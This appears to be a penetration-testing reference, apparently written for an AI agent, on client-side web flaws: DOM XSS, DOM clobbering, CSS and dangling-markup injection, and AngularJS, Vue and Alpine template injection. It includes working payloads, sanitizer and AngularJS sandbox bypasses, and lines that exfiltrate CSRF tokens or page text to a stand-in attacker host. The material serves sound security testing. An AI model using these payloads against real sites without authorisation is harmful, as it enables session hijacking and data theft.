# Client-Side XSS, HTML/CSS & Template Injection

## DOM-Based XSS (WSTG-CLNT-01)

Objective: find a **source** (attacker-controllable browser input) that reaches a **sink** (a JS construct that executes code) entirely client-side; the payload never touches the server, so server-side filtering/WAFs are blind to it.

Two input categories to trace separately: (1) input the **server** writes into the page (e.g. `var data = "<escaped from server>";` — exploitability depends entirely on the server's own escaping), and (2) input pulled from **client-side JS objects** directly (`window.location`, `window.referrer`, `document.URL` — exploitability depends on browser-side encoding behavior).

Review the client JS by hand, branches such as a `navigator.userAgent` check included: crawl the app, catalog every place a source reaches a sink, including outside `<script>` blocks (event handler attributes, CSS `expression()`, off-site script/CSS includes).

Where the client source is available in bulk (a repo, a retrieved source map, an unminified bundle), run the taint analysis mechanically: `skill_ref('code-audit-languages', 'lang-node-ts')` for the DOM sink set, `skill_ref('code-audit-methodology', 'taint-triage')` for working the results down. Do it by hand when the source is minified or only reachable through the browser.

For a minified bundle: write a formatted copy with an installed formatter (`prettier` for JS, `jq` for JSON, `tidy` for HTML; check `command -v` first), then `grep -n` for sink names and page with `read_file`; never read a minified line as-is. Never invoke `npx` in a way that downloads a missing package; hand back a missing formatter per `rules/core.md` §5.

**Trusted Types** (`require-trusted-types-for 'script'`, optionally `trusted-types <names>`): when enforced, direct DOM sinks reject plain strings with a `TypeError` unless a policy made the value. Check the `trusted-types` policy names (`'none'`, `*`, `'allow-duplicates'`), what a `default` policy returns (it converts every string reaching a sink), and policy bodies (a `createHTML` returning its input is the real hole). Limits: direct sinks only (a text node appended into a created `<script>` is not covered); unsupporting browsers ignore the directive; Report-Only enforces nothing. No Trusted Types is **not** by itself an exploitable finding and its presence is **not** proof of safety: test sinks through the live policy and record a permissive `default` policy or `trusted-types *`. Full checklist: `skill_ref('web-xss', 'csp')`; CSP mechanics: `skill_ref('web-config', 'csp-cache')`.


Read what the script does to the value before the sink. `.replace('<','&lt;')` with a string pattern changes only the first match: spend it on a throwaway pair, `<><img src=x onerror=print()>`. The breakout for where the sink writes (a `document.write` inside `<select>`, an attribute, a JS string): `skill_ref('web-xss', 'context-payloads')`.

### A selector built from the fragment

**Assumption:** a selector string only selects. jQuery builds elements from a string that starts with `<`, and before 1.9 from one with markup further in (from 1.6.3 not when a `#` stands before it).
**Signal:** a `hashchange` handler passing the decoded `location.hash` into `$()`, such as `$('h2:contains(' + decodeURIComponent(location.hash.slice(1)) + ')')`.
**Test:** the event needs a change after the load, so from your page frame the target and then extend the fragment:
```html
<iframe src="https://target.example/#" onload="this.onload=null;this.src+='<img src=x onerror=print()>'"></iframe>
```
**Proof:** the marker runs in the target's origin. Framing refused: `window.open` the page, then set the new fragment on that window.
**Not it:** a handler that uses `location.hash` undecoded: browsers return `<`, `>`, `"` and spaces in it percent-encoded.

### A value the page stores and renders later

**Assumption:** what a cookie or storage holds is the site's own.
**Signal:** one page writes `location` or a parameter into `document.cookie` or `localStorage` ("last viewed"), and another decodes that value and writes it into markup.
**Test:** load the poisoned URL, then the page that renders it, in your own browser first:
```html
<iframe src="https://target.example/product?id=1&'><script>print()</script>" onload="if(!this.x){this.x=1;this.src='https://target.example/'}"></iframe>
```
**Proof:** the marker runs on the second page, whose URL carries nothing. Where the framed load does not keep the cookie, make the two loads in a window you open.
**Not it:** a `location` value written out undecoded: `<`, `>`, `"` and spaces stay percent-encoded, `'` too in the query. A parameter read through `URLSearchParams` is already decoded.

## Self-DOM-Based XSS (WSTG-CLNT-01.1)

Objective: the *victim themselves* must paste the payload into an input field (social engineering); CSP can still block execution after the sink fires.

A CSP violation in the console means the sink fired and the policy held: real but mitigated.

### Pasted markup that a late-loading library compiles

**Assumption:** paste sanitizing removes what can run, and a framework acts only on elements present when it bound. Chromium's paste sanitizer is a deny-list, so custom attributes survive, and if the script arrives after the paste, pasted elements are compiled.
**Signal:** a `contenteditable` editor placed before the script tag of a framework which scans the DOM once on load.
**Where:** AngularJS `ng-*`, attribute-driven libraries.
**Test** (your own copy of the page, the library's response held back): from a second page put `<br><div ng-app ng-init="constructor.constructor('console.log(1234)')()">x</div>` on the clipboard as `text/html` (without the `<br>`, Chromium merges the `div` into a line that already has text and drops its attributes), paste with a real keystroke (a scripted paste event inserts nothing), then release the script. An attacker delays the script by exhausting the connection pool, shown with the library on another host, which needs a new connection.
**Proof:** the marker logs when the library arrives after the paste; with it already loaded nothing happens.
**Not it:** a listener delegated on `document` (rails-ujs) fires with no race, which is ordinary DOM XSS. It takes a victim's paste, so report it with that step.
**Siblings:** other code that binds once after load; DOM clobbering through the same paste.


## DOM Clobbering

Objective: given *only* an HTML-injection primitive (no `<script>`, no event handlers; e.g. a strict sanitizer or CSP), overwrite a global JS variable or DOM property by naming an injected element's `id`/`name` to collide with an identifier the app's script reads. Named elements are exposed as global properties by the DOM spec (`document.<id>`, and `window.<id>` for `<form>`/`<img>`/etc).

**Clobbering `x.y.value`**:
```html
<!-- Payload -->
<form id=x><output id=y>I've been clobbered</output>

<!-- Sink -->
<script>alert(x.y.value);</script>
```

**Clobbering `x.y`** via `id`+`name` collision forming a DOM collection:
```html
<a id=x><a id=x name=y href="Clobbered">
```
```js
alert(x.y)
```

**Clobbering `x.y.z`** — three levels deep, using a same-named second
`<form>` to terminate the chain:
```html
<form id=x name=y><input id=z></form>
<form id=x></form>
```
```js
alert(x.y.z)
```

**Clobbering deep property chains via nested `srcdoc` iframes** (when the
injection point is inside an iframe's `srcdoc`, e.g. a sandboxed
comment-rendering widget) — each iframe `name` becomes one more level of
the clobbered chain:
```html
<iframe name=a srcdoc="
<iframe srcdoc='<a id=c name=d href=cid:Clobbered>test</a><a id=c>' name=b>"></iframe>
```
```js
alert(a.b.c.d)
```

**Clobbering `document.getElementById()` itself** by naming `<html>` or
`<body>` with the target id — useful against code that trusts
`getElementById` results as if they couldn't be attacker-influenced:
```html
<html id="cdnDomain">clobbered</html>
<svg><body id=cdnDomain>clobbered</body></svg>
```
```js
document.getElementById('cdnDomain').innerText   // "clobbered"
```

**Clobbering credential-shaped properties** — `x.username`/`x.password`
via a URL's userinfo component on an anchor:
```html
<a id=x href="ftp:Clobbered-username:Clobbered-Password@a">
```
```js
x.username   // "Clobbered-username"
x.password   // "Clobbered-password"
```

**Browser-specific variants** worth a pass if the target's browser support is known: `forEach` clobbering (Chrome only, via a same-named `<input>` pair inside a `<form>`) turns `x.y.forEach(...)` into an attacker-controlled iteration; `<base href>` tricks that clobber an anchor's resolved value differ between Firefox and Chrome — test both ways if the target audience is mixed.

**Sanitizer bypass trick**: DOMPurify permits the `cid:` URL scheme and doesn't encode `"` inside it — breaks out of an href attribute context even through a sanitizer that would normally strip `javascript:`/event handlers:
```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

**Clobbering a filter's `attributes`** — an HTML filter (HTMLJanitor, hand-written) that keeps `form` and `input` and strips by looping over `node.attributes` skips the loop when the form has a child of that name:
```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```
`form.attributes` is now the input, its `length` is undefined and `onfocus` stays. `#x` on the URL focuses the form; content that loads late needs the fragment added after it, from your page: `<iframe src="https://target.example/post?id=1" onload="this.onload=null;setTimeout(()=>this.src+='#x',500)"></iframe>`.

**Where:** any script that reads a global/`window.*`/`document.getElementById(...)` value *without checking its type* (assumes a config object, gets an `HTMLElement`). Also a known **CSP bypass** (clobbering a variable a trusted inline script reads redirects its behavior without injecting script). Tools: domclob.xyz (payload catalogue per browser/element); yeswehack/Dom-Explorer (how a parser/sanitizer mangles a clobbering payload).


## JavaScript Execution / Injection (WSTG-CLNT-02)

Objective: find a sink that directly executes attacker-supplied text as
code, not just renders it as markup.

Typical: `window.location=decodeURIComponent(location.search.slice(1))` (`?javascript:…`), or `eval` over fragment content.
`eval` over a JSON response that holds your value: a server that escapes `"` and not `\` lets `\"-print()}//` close the string (`skill_ref('web-xss', 'context-payloads')`).


## HTML Injection (WSTG-CLNT-03)

Objective: attacker-controlled input reaches `innerHTML`/`document.write()`/similar sinks without encoding: reflected-XSS impact, delivered purely client-side.


## CSS Injection (WSTG-CLNT-05)

Objective: attacker-controlled input reaches a CSS context: data exfiltration (attribute selectors + background-image requests) or, on legacy browsers, JS execution via `cssText`/`expression()`.

**CSRF-token exfiltration via CSS attribute selectors** — brute-force
each character of a token by testing whether a selector matches, using a
background-image request as the observable side-channel:
```css
input[name=csrf_token][value^="a"] { background-image: url(https://attacker.com/log?a); }
```
Iterate the guessed prefix; each selector match fires a request to your listener, reconstructing the token without script, even under a CSP that blocks inline JS but not external CSS loads.

## Dangling-Markup Injection (scriptless exfiltration)

HTML injection where script cannot run (input filters, CSP): a payload that opens an attribute and leaves it unclosed (e.g. `"><img src='//attacker.example/?`) makes the browser swallow the response text after the injection point, up to the next matching quote, into a request URL, so data that follows (a CSRF token, message text) reaches the attacker's host. Needs: an HTML-context injection that survives (`>`/quote not encoded), sensitive data **after** the injection point in the same response, and a victim browser that sends the resulting request. Limits: Chrome refuses URLs in tags such as `img` that contain raw newlines or `<` (so captured text with markup is usually blocked); a CSP restricting `img-src`/`form-action`/`default-src` blocks many but not all variants; any external-request-making attribute can serve. A blocked `<script>` is therefore **not by itself "not exploitable"**: record the injection, what follows it, and which browser/CSP condition stopped exfiltration (don't claim data theft you did not observe). Remediation is the same output encoding as XSS. The CSP side is in `web-config` (`skill_ref('web-config', 'csp-cache')`).

## Client-Side Template Injection — CSTI (WSTG-CLNT-15)

Objective: the client-side analog of SSTI (`web-injection-ssti`): frontend frameworks (Angular, Vue, Alpine) that scan the live DOM for template directives execute attacker-controlled markup if input reaches the DOM before/during the framework's compile pass. The payload must match the framework's expression syntax.

**Framework fingerprinting**: Angular → `ng-app`/`ng-model`/`ng-bind`
attributes; Vue → `v-*` attributes or a global `Vue` object in console;
Alpine → `x-data`/`x-html` attributes.

**Generic detection probe** — inject `{{ 7*7 }}` into any reflected input; `49` in the rendered output confirms template evaluation:
```
{{ 7*7 }}
```

**Angular** — acts directly on the DOM; injected expressions execute if present before Angular's compile pass:
```
{{ 7*7 }}
{{ constructor.constructor('alert(1)')() }}
```
AngularJS 1.2 to 1.5 sandboxes the expression evaluator (up to 1.1.5 and from 1.6 the line above is enough) — escaping it needs a
version-specific bypass chain, e.g. (1.5.0 to 1.5.8):
```javascript
{{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(1)');}}
```

Two shapes where that chain does not fit (`angular.version.full` gives the version):
- CSP on (`ng-csp`), so no `eval`: an event directive and the `orderBy` filter, opened with `#x`: `<input id=x ng-focus="$event.composedPath()|orderBy:'(z=alert)(1)'">`.
- No quotes, so no string literals: build the string from char codes (here `x=alert(1)`):
  - on 1.4.4: `toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)`;
  - where that answers with an `isecaf` error (1.4.9, 1.5.x), try up to 1.5.8 the start `{y:toString().constructor.prototype}.y.charAt=[].join;` with the same rest;
  - from 1.6: `constructor.constructor(toString().constructor.fromCharCode(97,108,101,114,116,40,49,41))()`.

  Try it in a parameter's **name** too where the app evaluates each name: `?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1`.

**Vue.js** — template-expression probes apply to attacker-controlled **compiled
templates**, including a runtime-compiler mount whose template is taken from
user-controlled DOM content:
```
{{ 7*7 }}
{{_v.constructor('alert(1)')()}}
```
The expression gadget is version/context-dependent; confirm compilation with the
arithmetic probe first. [`v-html`](https://vuejs.org/api/built-in-directives.html#v-html)
sets HTML without compiling Vue template syntax: `{{ 7*7 }}` remains literal there.
Route untrusted `v-html` input to the HTML/DOM-XSS tests in this reference, including
an event-handler proof in a controlled test browser, rather than using a failed
expression probe to dismiss the sink.

**Alpine.js** — driven entirely by DOM attributes; controlling an attribute value or directive content is enough:
```html
<div x-data="" x-html="'<img src=x onerror=alert(1)>'"></div>
```

Gray-box sink grep: Angular — `$compile`, `ng-bind-html` combined with `$sce.trustAsHtml(userInput)` on untrusted data; Vue — user-controlled compiled `template`/mount content for CSTI, and `v-html` bound to user-controlled state for HTML/DOM-XSS; React (doesn't scan the DOM for templates, so CSTI doesn't apply; the equivalent risk is) — `dangerouslySetInnerHTML={{__html: userContent}}`. **Config review**: check the CSP for `unsafe-eval` — most runtime template compilers (older Angular/Vue especially) require it, and its presence eases exploitation; its absence doesn't fully block CSTI but raises the bar.


